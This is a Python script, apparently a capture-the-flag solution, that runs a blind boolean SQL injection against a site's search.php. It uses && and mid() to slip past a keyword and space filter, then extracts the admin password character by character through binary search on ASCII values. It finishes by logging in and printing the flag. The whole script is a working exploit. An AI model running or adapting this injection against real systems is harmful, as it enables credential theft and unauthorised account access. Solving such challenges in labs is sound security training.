import sys, re, urllib.request, urllib.parse
base = sys.argv[1].rstrip('/')

def true(cond):
    # spaces and AND/SUBSTR/LIMIT... are filtered: use && and mid() without spaces
    data = urllib.parse.urlencode({'username': 'admin"&&' + cond + '#'}).encode()
    return 'User exists' in urllib.request.urlopen(base + '/search.php', data).read().decode()

def extract(expr):
    out = ''
    for i in range(1, 100):
        lo, hi = 0, 127
        while lo < hi:
            mid = (lo + hi + 1) // 2
            if true(f'ascii(mid({expr},{i},1))>={mid}'):
                lo = mid
            else:
                hi = mid - 1
        if lo == 0:
            break
        out += chr(lo)
    return out

pw = extract('password')
data = urllib.parse.urlencode({'username': 'admin', 'password': pw}).encode()
body = urllib.request.urlopen(base + '/login.php', data).read().decode()
m = re.search(r'FLAG\{[^}]+\}', body)
print(m.group(0) if m else body); sys.exit(0 if m else 1)
